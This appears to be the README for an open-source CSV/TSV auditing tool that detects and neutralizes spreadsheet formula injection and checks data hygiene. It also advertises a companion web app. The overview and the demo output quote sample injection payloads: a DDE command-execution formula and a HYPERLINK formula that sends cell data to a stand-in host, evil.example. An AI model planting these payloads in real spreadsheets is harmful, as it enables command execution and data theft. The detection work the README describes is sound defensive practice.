# csv-formula-audit

**Zero-dependency offline CLI & GitHub Action to audit CSV & TSV files for OWASP Excel formula injections, UTF-8 BOMs, schema header drift, mixed date formats, and exact/fuzzy duplicate keys — and sanitize them to clean RFC 4180 CSV.**

[![CI](https://github.com/CHInatsuShita/csv-formula-audit/actions/workflows/ci.yml/badge.svg)](https://github.com/CHInatsuShita/csv-formula-audit/actions/workflows/ci.yml)
[![Release v1.0.0](https://img.shields.io/github/v/release/CHInatsuShita/csv-formula-audit?color=8957e5)](https://github.com/CHInatsuShita/csv-formula-audit/releases/tag/v1.0.0)
[![MIT License](https://img.shields.io/badge/license-MIT-blue.svg)](./LICENSE)
[![Zero Dependencies](https://img.shields.io/badge/dependencies-0-brightgreen.svg)](./package.json)
[![Node >=20](https://img.shields.io/badge/node-%3E%3D20-brightgreen.svg)](https://nodejs.org/)

---

## Why audit CSV & TSV files before opening or importing?

Unchecked exports from CRMs, webhooks, web forms, and vendor portals routinely carry two classes of hidden damage:

1. **Spreadsheet Formula Injection (OWASP CSV Injection)** — attacker-controlled fields starting with `=`, `+`, `-`, `@`, `\t`, or `\r` execute silently when opened in Excel, LibreOffice Calc, or Google Sheets (`=cmd|' /C calc'!A0`, `=HYPERLINK(...)` exfiltration, `+1+1`, `@SUM(...)`).
2. **Silent Data Hygiene Drift** — leading UTF-8 BOMs (`0xEF 0xBB 0xBF`) that break header matching, renamed/missing columns across monthly exports, mixed `MM/DD/YYYY` vs `YYYY-MM-DD` vs `DD-Mon-YY` dates that scramble sorting, and exact or typo/alias duplicate keys.

`csv-formula-audit` runs **100% locally with zero runtime dependencies** (Node.js 20+):

- **Precision OWASP Formula Injection Firewall** — catches `=`, `+`, `-`, `@`, `\t`, and `\r` triggers in both headers and data cells, classifying DDE commands (`critical`), external fetch/hyperlink exfiltration (`high`), formula evaluations (`high`), and control prefixes (`medium`), while **never false-positiving** on benign negative/signed numbers (`-42.50`, `+$1,250.00`, `-12.5%`), international phone numbers (`+1-555-234-5678`), dash placeholders (`-`), or already-neutralized cells (`'=...`).
- **UTF-8 BOM & Structural Checks** — flags leading UTF-8 BOMs, duplicate/empty headers, ragged rows, and malformed RFC 4180 quoting.
- **Multi-File Schema Header Drift** — compares 2+ CSV/TSV files against a baseline to flag missing columns, extra columns, casing/format drift, column reordering, and likely renames (`company` → `company_name`).
- **Mixed Date Format Detection** — catches mixed `YYYY-MM-DD`, `MM/DD/YYYY`, `DD/MM/YYYY`, `DD-Mon-YY`, and text date styles across columns with smart `DD/MM` vs `MM/DD` disambiguation.
- **Exact & Fuzzy Duplicate Keys (`--key email` / `dedupe-key`)** — finds case/whitespace exact duplicates plus email alias variants (`alice.chen+promo@acme.io` ↔ `alice.chen@acme.io`), local/domain typos (`alcie.chen@acme.io`, `gmial.com`), and punctuation variants while guarding against sequential numeric IDs (`user1` vs `user2`).
- **One-Command RFC 4180 Sanitizer (`--sanitize --out <file>`)** — neutralizes formula payloads with the OWASP-recommended leading apostrophe (`'`), strips UTF-8 BOMs, and writes clean RFC 4180 CSV.

---

## Use in GitHub Actions (`uses: CHInatsuShita/csv-formula-audit@v1`)

Gate pull requests, data exports, and ETL artifacts automatically — with **zero `npm install`**, inline PR annotations, and a Markdown audit table written directly to `$GITHUB_STEP_SUMMARY`.

### Copy-Paste Workflow

```yaml
name: CSV Security & Hygiene Audit

on:
  pull_request:
  push:
    branches: [main]

permissions:
  contents: read

jobs:
  audit-csv:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4

      - name: Audit CSV/TSV files for formula injections & hygiene drift
        id: csv_audit
        uses: CHInatsuShita/csv-formula-audit@v1
        with:
          path: data/exports        # file, directory, or newline/comma-separated paths (default: '.')
          dedupe-key: email         # optional column for exact + fuzzy duplicate detection
          fail-on-issues: 'true'    # set 'false' to report & set outputs without failing the step
          write-summary: 'true'     # write Markdown summary tables to $GITHUB_STEP_SUMMARY

      - name: Inspect audit outputs
        if: always()
        env:
          AUDIT_STATUS: ${{ steps.csv_audit.outputs.status }}
          FILES_SCANNED: ${{ steps.csv_audit.outputs.files-scanned }}
          FORMULA_INJECTIONS: ${{ steps.csv_audit.outputs.formula-injections }}
          ISSUES_FOUND: ${{ steps.csv_audit.outputs.issues-found }}
        run: |
          echo "Status: $AUDIT_STATUS"
          echo "Files scanned: $FILES_SCANNED"
          echo "Formula injections: $FORMULA_INJECTIONS"
          echo "Total issues: $ISSUES_FOUND"
```

### Action Inputs

| Input | Required | Default | Description |
| :--- | :---: | :--- | :--- |
| `path` | No | `.` | File, directory (recursively scans `.csv` & `.tsv`, skipping `.git` and `node_modules`), or newline/comma-separated paths. |
| `dedupe-key` | No | `''` | Optional column header (e.g. `email`) to check for exact and fuzzy duplicate keys across scanned files. |
| `fail-on-issues` | No | `'true'` | Exit non-zero when formula injections or spreadsheet hygiene issues are found. Set to `'false'` for advisory reporting. |
| `write-summary` | No | `'true'` | Append a Markdown audit overview, file inventory, and escaped findings table to `$GITHUB_STEP_SUMMARY`. |

### Action Outputs

| Output | Example | Description |
| :--- | :--- | :--- |
| `formula-injections` | `3` | Total OWASP spreadsheet formula injection payloads detected across headers and cells. |
| `issues-found` | `5` | Total security and hygiene issues detected (formula injections, UTF-8 BOMs, schema drift, structural errors, mixed dates, duplicates). |
| `files-scanned` | `2` | Total number of `.csv` / `.tsv` files scanned. |
| `status` | `pass` / `fail` | Overall audit status (`pass` when `issues-found == 0`, otherwise `fail` even if `fail-on-issues` is `'false'`). |

> **Tip:** Need to fix flagged files interactively — mapping drifted headers across `.xlsx`/`.csv`/`.tsv` exports, resolving fuzzy duplicate clusters, normalizing dates, and neutralizing formula cells without uploading data to a cloud SaaS? Open them offline in the **[SheetMerge Web App](https://sheetmerge.pages.dev)** from **[ZeroUpload Studio](https://zeroupload-hub.pages.dev)**.

---

## CLI Quickstart

Requires **Node.js 20+** (no `npm install` needed — zero dependencies!).

```bash
git clone https://github.com/CHInatsuShita/csv-formula-audit.git
cd csv-formula-audit
```

### 1. Run the built-in multi-file security & hygiene demo

```bash
node bin/csv-formula-audit.mjs --demo
```

Sample output:

```text
csv-formula-audit (built-in multi-file security & hygiene demo)
Files: 2 | Rows: 8 | Issues: 9
  • demo-leads-q1.csv (5 rows, 6 cols, delim=",", BOM=YES, sha256=843dc28349cc82fa…)
  • demo-leads-q2.csv (3 rows, 6 cols, delim=",", BOM=no, sha256=8f414c70332880ca…)
Verdict: FAIL — 9 SECURITY / HYGIENE ISSUE(S) DETECTED

OWASP Formula Injection Payloads (4):
  ✗ [CRITICAL] demo-leads-q1.csv | Row #2 (line 3) col "company" | trigger = (dde_command)
    Value:     =cmd|' /C calc'!A0
    Reason:    Potential DDE command execution payload (= prefix)
    Neutral:   '=cmd|' /C calc'!A0
  ✗ [HIGH] demo-leads-q1.csv | Row #2 (line 3) col "notes" | trigger = (external_exfil)
    Value:     =HYPERLINK("https://evil.example/?d="&A2,"View Invoice")
    Reason:    External fetch or hyperlink formula injection (HYPERLINK)
    Neutral:   '=HYPERLINK("https://evil.example/?d="&A2,"View Invoice")
  ✗ [HIGH] demo-leads-q1.csv | Row #3 (line 4) col "notes" | trigger + (formula_eval)
    Value:     +1+1
    Reason:    Spreadsheet formula evaluation trigger (+ prefix)
    Neutral:   '+1+1
  ✗ [CRITICAL] demo-leads-q1.csv | Row #4 (line 5) col "notes" | trigger @ (dde_command)
    Value:     @SUM(1+1)*cmd|' /C calc'!A0
    Reason:    Potential DDE command execution payload (@ prefix)
    Neutral:   '@SUM(1+1)*cmd|' /C calc'!A0

UTF-8 BOM Detected (1):
  ! demo-leads-q1.csv — UTF-8 BOM (0xEF 0xBB 0xBF) detected at start of file

Schema Header Drift (1 file(s) differ from baseline):
  ! demo-leads-q2.csv vs baseline demo-leads-q1.csv
    Missing columns: company, notes
    Extra columns:   company_name, utm_source
    Likely renames:  "company" -> "company_name" (100%)

Mixed Date Formats (1 column(s)):
  ! Column "signup_date" mixes: YYYY-MM-DD (5), MM/DD/YYYY (2), DD-Mon-YY (1)

Exact Duplicate Keys on "email" (1):
  ! "alice.chen@acme.io" ×2 -> demo-leads-q1.csv:row#1, demo-leads-q1.csv:row#3

Fuzzy Duplicate Keys on "email" (1 cluster(s)):
  ~ [email_alias, sim=0.96] alice.chen@acme.io  <->  alcie.chen@acme.io  <->  alice.chen+promo@acme.io
```

### 2. Audit & sanitize your own CSV/TSV files

```bash
# Audit one or more CSV/TSV exports for formula injections, BOMs, schema drift, dates, and duplicates
node bin/csv-formula-audit.mjs ./q1-leads.csv ./q2-leads.tsv --key email

# Machine-readable JSON output for GitHub Actions / ETL gates
node bin/csv-formula-audit.mjs ./vendor-export.csv --key email --json

# Neutralize formula injections (leading '), strip UTF-8 BOM, and emit clean RFC 4180 CSV
node bin/csv-formula-audit.mjs ./dirty-export.csv --sanitize --out ./clean-export.csv
```

### CLI Exit Codes

| Code | Meaning |
| :--- | :--- |
| `0` | **CLEAN** — No formula injections or hygiene errors found (or all issues resolved by `--sanitize --out`) |
| `1` | **FAIL** — Formula injections or spreadsheet hygiene errors found |
| `2` | **ERROR** — Invalid CLI flags, unreadable/binary file, malformed CSV, or missing `--key` column |

---

## Programmatic API

```js
import fs from 'node:fs/promises';
import { auditCsvText, sanitizeCsvInputs } from './src/audit.mjs';

const raw = await fs.readFile('./vendor-export.csv', 'utf8');
const report = auditCsvText(raw, { fileName: 'vendor-export.csv', key: 'email' });

if (!report.passed) {
  console.log(report.summary, report.findings.formulaInjections);
  const { csv, cellsNeutralized } = sanitizeCsvInputs([
    { fileName: 'vendor-export.csv', text: raw },
  ]);
  await fs.writeFile('./vendor-export.clean.csv', csv, 'utf8');
  console.log(`Neutralized ${cellsNeutralized} formula cell(s).`);
}
```

---

## Need to visually map schemas, merge `.xlsx` + `.csv` + `.tsv`, and resolve duplicates offline?

`csv-formula-audit` is ideal for GitHub Actions pull-request gates, terminal audits, pre-commit hooks, and ETL pipelines.

When you need an interactive visual workbench to **merge misaligned `.csv`, `.tsv`, and Excel (`.xlsx`) files** without uploading sensitive customer or financial spreadsheets to a cloud SaaS, try the **[SheetMerge Web App](https://sheetmerge.pages.dev)** — part of **[ZeroUpload Studio](https://zeroupload-hub.pages.dev)**, a suite of 100% browser-local privacy tools:

- Runs **100% locally in browser memory** (zero file uploads; works offline after load).
- Interactive **multi-file schema mapper** with confidence scoring and custom column mapping.
- **Visual exact & fuzzy duplicate review** with 3 conflict-resolution policies (`keep-newest`, `keep-richest`, `keep-first`).
- Built-in **OWASP formula-injection neutralization**, ISO-8601 date & currency normalization, clean CSV + 2-sheet `.xlsx` export, and printable **SHA-256 Hygiene Audit Certificates**.
- Free for up to 25 merged rows (no signup, no watermark); optional one-time `$19` Pro unlock.

---

## Running Tests

```bash
npm test
```

## License

MIT © 2026 CHInatsuShita
